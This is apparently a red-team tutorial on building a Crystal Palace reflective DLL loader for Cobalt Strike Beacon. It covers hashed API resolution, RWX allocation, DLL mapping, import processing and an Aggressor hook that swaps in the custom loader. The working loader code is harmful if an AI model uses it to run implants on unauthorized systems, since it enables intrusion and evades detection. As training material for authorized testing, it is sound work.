# Simple Loader

This lesson will walk through how to write a simple loader using Crystal Palace (based on the [Simple Loader](https://tradecraftgarden.org/simple.html) example from the [Tradecraft Garden](https://tradecraftgarden.org/tradecraft.html)) and hook it into the Cobalt Strike framework.  But before getting started, I highly recommend watching the [Tradecraft Garden Overview](https://tradecraftgarden.org/videos.html) by Raffi.

## Entry point

The entry point of your loader will simply be called `go`.  A basic loader will not typically need to return anything or expect any input parameters.  However, you can change this, which we'll see with the postex loader.

```c
#include <windows.h>

DECLSPEC_IMPORT LPVOID WINAPI KERNEL32$VirtualAlloc ( LPVOID, SIZE_T, DWORD, DWORD );

void go ( ) {
    ...
}
```

## Function resolving

Crystal Palace supports 'dynamic function resolution' using the `MODULE$Function` pattern for referencing Windows APIs.  The implementation in Crystal Palace is quite unique though, and must be paired with a _resolve_ function.  This function is responsible for returning a pointer to the API in question.  You can implement this in anyway that you like, but a quick and easy method is to use functions provided by Crystal Palace's [standard library](https://tradecraftgarden.org/libtcg.html).

```c
#include "tcg.h"

FARPROC resolve ( DWORD mod_hash, DWORD func_hash )
{
    HANDLE module = findModuleByHash ( mod_hash );
    return findFunctionByHash ( module, func_hash );
}
```

_findModuleByHash_ gets a reference to the Process Environment Block (PEB) and walks the process' _InMemoryOrderModuleList_ until it finds the target module.  _findFunctionByHash_ then walks the Export Address Table (EAT) of a specific module until it finds the target function.

In other PIC frameworks, developers have to manually generate ROR13 hashes of every module and API they want to resolve, but Crystal Palace can do this for us.  By using `dfr "resolve" "ror13"` in the spec file, Crystal Palace will automatically generate the hashes for "KERNEL32" and "VirtualAlloc", and inserts `call` instructions to _resolve_ within the final PIC.

If we were to disassemble the COFF, we'd just see references to ___imp_KERNEL32$VirtualAlloc_.

```
0000000000000081 488B0500000000   mov    __imp_KERNEL32$VirtualAlloc,%rax
0000000000000088 FFD0             call   *%rax
```

In the final PIC produced by Crystal Palace, these have been replaced with calls to the resolve function with the inserted ROR hashes.

```
0000000000000051 B95BBC4A6A   mov    $0x6A4A`BC5B,%ecx
0000000000000056 BA54CAAF91   mov    $0x91AF`CA54,%edx
000000000000005B E8CE000000   call   resolve
```

The dfr command also supports "string" as a method, where instead of generating ROR13 hashes, it will pass the module and function names as strings to the resolve method.  This can also be leveraged in a postex loader that uses 'smartinject'.  The implementation for the resolve function could look like this:

```c
DECLSPEC_IMPORT HMODULE WINAPI KERNEL32$GetModuleHandleA ( LPCSTR );

FARPROC resolve_ext ( char * mod_name, char * func_name )
{
    HANDLE module = KERNEL32$GetModuleHandleA ( mod_name );

    if ( module == NULL ) {
        module = LoadLibraryA ( mod_name );
    }

    return GetProcAddress ( module, func_name );
}
```

## Linked resources

Crystal Palace uses gcc's section attribute as a convention for appending resources to a loader.  For every resource that you want to link to a loader (and yes, you can have multiple), you will use a different section.

```c
char _DLL_ [0] __attribute__ ( ( section ( "dll" ) ) );
```

In x64, you can just reference these by pointer, e.g. `( char * ) &_DLL_`.  These can be wrapped in dedicated functions for each resource:

```c
char * find_appended_dll ( ) {
	return ( char * ) &_DLL_;
}
```

Or used with a generic macro:

```c
#define GETRESOURCE(x) ( char * ) &x
...
char * dll = GETRESOURCE ( _DLL_ );
```

## IMPORTFUNCS

Two functions provided via tcg.h - _PicoLoad_ and _ProcessImports -_ require access to the LoadLibraryA and GetProcAddress APIs to function.  These are needed to ensure any modules that a PICO or DLL are dependant on are properly imported and resolved.

```c
typedef struct {
    __typeof__(LoadLibraryA)   * LoadLibraryA;
    __typeof__(GetProcAddress) * GetProcAddress;
} IMPORTFUNCS;
```

The structure is already defined in the the tcg header and look like this:

You will often see blocks of code that look like this:

```c
/* setup our IMPORTFUNCS data structure */
IMPORTFUNCS funcs;
funcs.LoadLibraryA   = LoadLibraryA;
funcs.GetProcAddress = GetProcAddress;

...

/* process the DLL's imports */
ProcessImports ( &funcs, &data, dst );
```

This is potentially quite confusing because there are no DFR references for these two APIs.  This is purely a 'convenience' thing provided by Crystal Palace, as it will implicitly assume that LoadLibraryA and GetProcAddress mean KERNEL32GetProcAddress respectively.

## Putting it together

Putting everything together yields a simple DLL loader:

```c
#include <windows.h>
#include "tcg.h"

DECLSPEC_IMPORT LPVOID WINAPI KERNEL32$VirtualAlloc ( LPVOID, SIZE_T, DWORD, DWORD );

char _DLL_ [0] __attribute__ ( ( section ( "dll" ) ) );

#define GETRESOURCE(x) ( char * ) &x

void go ( )
{
	/* populate funcs */
	IMPORTFUNCS funcs;
	funcs.LoadLibraryA   = LoadLibraryA;
	funcs.GetProcAddress = GetProcAddress;

	/* get the DLL appended to the loader */
	char * dll_src = GETRESOURCE ( _DLL_ );

	/* parse its headers */
	DLLDATA dll_data;
	ParseDLL ( dll_src, &dll_data );

	/* allocate some RWX memory */
	char * dll_dst = KERNEL32$VirtualAlloc ( NULL, SizeOfDLL ( &dll_data ), MEM_COMMIT | MEM_RESERVE | MEM_TOP_DOWN, PAGE_EXECUTE_READWRITE );

	/* copy it into memory */
	LoadDLL ( &dll_data, dll_src, dll_dst );

	/* process its imports */
	ProcessImports ( &funcs, &dll_data, dll_dst );

	/* get its entry point */
	DLLMAIN_FUNC entry_point = EntryPoint ( &dll_data, dll_dst );

	/* call it twice for Beacon */
	entry_point ( ( HINSTANCE ) dll_dst, DLL_PROCESS_ATTACH, NULL );
	entry_point ( ( HINSTANCE ) ( char * ) go, 0x4, NULL );
}

FARPROC resolve ( DWORD mod_hash, DWORD func_hash )
{
    HANDLE module = findModuleByHash ( mod_hash );
    return findFunctionByHash ( module, func_hash );
}
```

Beacon (and its postex DLLs) have a calling convention where their entry point needs to be called multiple times so they can bootstrap themselves prior to execution.  You call it the first time using a _fdwReason_ value of 1 (DLL_PROCESS_ATTACH), while passing the DLL's own base address; then call it a second time using a _fdwReason_ of 4, while passing the base address of the loader.  This last one is needed so that if `stage.cleanup` (or `post-ex.cleanup`) are set to true, the DLL can free the loader from memory.

## Makefile & specification file

Crystal Palace uses mingw-w64 to compile the source code to object files.  Here's a typical _Makefile_:

```bash
CC_64=x86_64-w64-mingw32-gcc

all: bin/loader.x64.o

bin:
	mkdir bin

bin/loader.x64.o: bin
	$(CC_64) -DWIN_X64 -shared -Wall -Wno-pointer-arith -c src/loader.c -o bin/loader.x64.o

clean:
	rm -f bin/*
```

Simply run `make clean` and `make all` to produce new COFFs.  Crystal Palace then uses proprietary specification files to process and combine resources with a loader.  A simple spec file can look like this:

```bash
x64:
	load "bin/loader.x64.o"        # read the loader COFF
		make pic +gofirst          # turn it into PIC and ensure the go function is at the start
		dfr "resolve" "ror13"      # use ror13 with the resolve method for resolving dfr functions
		mergelib "libtcg.x64.zip"  # merge the shared library

	push $DLL       # read the dll being provided
		link "dll"  # link it to the "dll" section in the loader

	export  # export the final pic
```

> [!INFO] Info
> Crystal Palace does assume that the COFFs are pre-built when a specification file is processed, so make sure to always run your build whenever you make changes to your loader.

## Aggressor

The final step is to integrate the Crystal Palace loader into Cobalt Strike's payload generation workflow.  When a new stageless payload is generated, the [BEACON_RDLL_GENERATE](https://hstechdocs.helpsystems.com/manuals/cobaltstrike/current/userguide/content/topics_aggressor-scripts/as-resources_hooks.htm#BEACON_RDLL_GENERATE) hook allows operators to replace Cobalt Strike's default loader with a custom one.  Three arguments are passed:

- $1 is the Beacon payload file name.
- $2 is the raw Beacon DLL.
- $3 is the payload architecture.

Most prepended loaders would simply be read from disk and combined with Beacon, e.g:

```c
set BEACON_RDLL_GENERATE
{
    local ( '$beacon $arch $loader_path $file_handle $ldr' );

    $beacon = $2;
    $arch   = $3;

    $loader_path = getFileProper ( script_resource ( ), "loader." . $arch . ".bin" );
    $file_handle = openf ( $loader_path );
    $ldr         = readb ( $file_handle, -1 );

    closef ( $file_handle );

    return $ldr . $beacon;
}
```

However, we need to pass the Beacon DLL to Crystal Palace and have it process it via the specification file instead.  The first step is to ensure a copy of _crystalpalace.jar_ exists inside the Cobalt Strike client directory (alongside _cobaltstrike-client.jar)_.

Then we use the `import` keyword in Aggressor to access the required Java classes.

```java
import crystalpalace.spec.* from: crystalpalace.jar;
import java.util.HashMap;
```

Instead of reading the loader directly, we call the Crystal Palace Java API, providing the path to the specification file and the raw Beacon DLL.  For example:

```c
set BEACON_RDLL_GENERATE
{
    local ( '$beacon $arch $spec_path $spec $final' );

    $beacon = $2;
    $arch   = $3;

    if ( $arch eq "x86" ) {
        warn ( "Crystal Kit is x64 only" );
        return $null;
    }

    # get path to spec file
    $spec_path = getFileProper ( script_resource ( "udrl" ), "loader.spec" );

    # parse the spec
    $spec = [ LinkSpec Parse: $spec_path ];

    # apply the spec
    $final = [ $spec run: $beacon, [ new HashMap ] ];

    if ( strlen ( $final ) == 0 )
    {
        warn ( "Failed to build payload" );
        return $null;
    }

    # return the output from crystal palace
    return $final;
}
```

The output will be a PIC blob that contains the loader and Beacon DLL.  If anything fails and the script returns `$null`, it tells Cobalt Strike to fallback to its default loader.
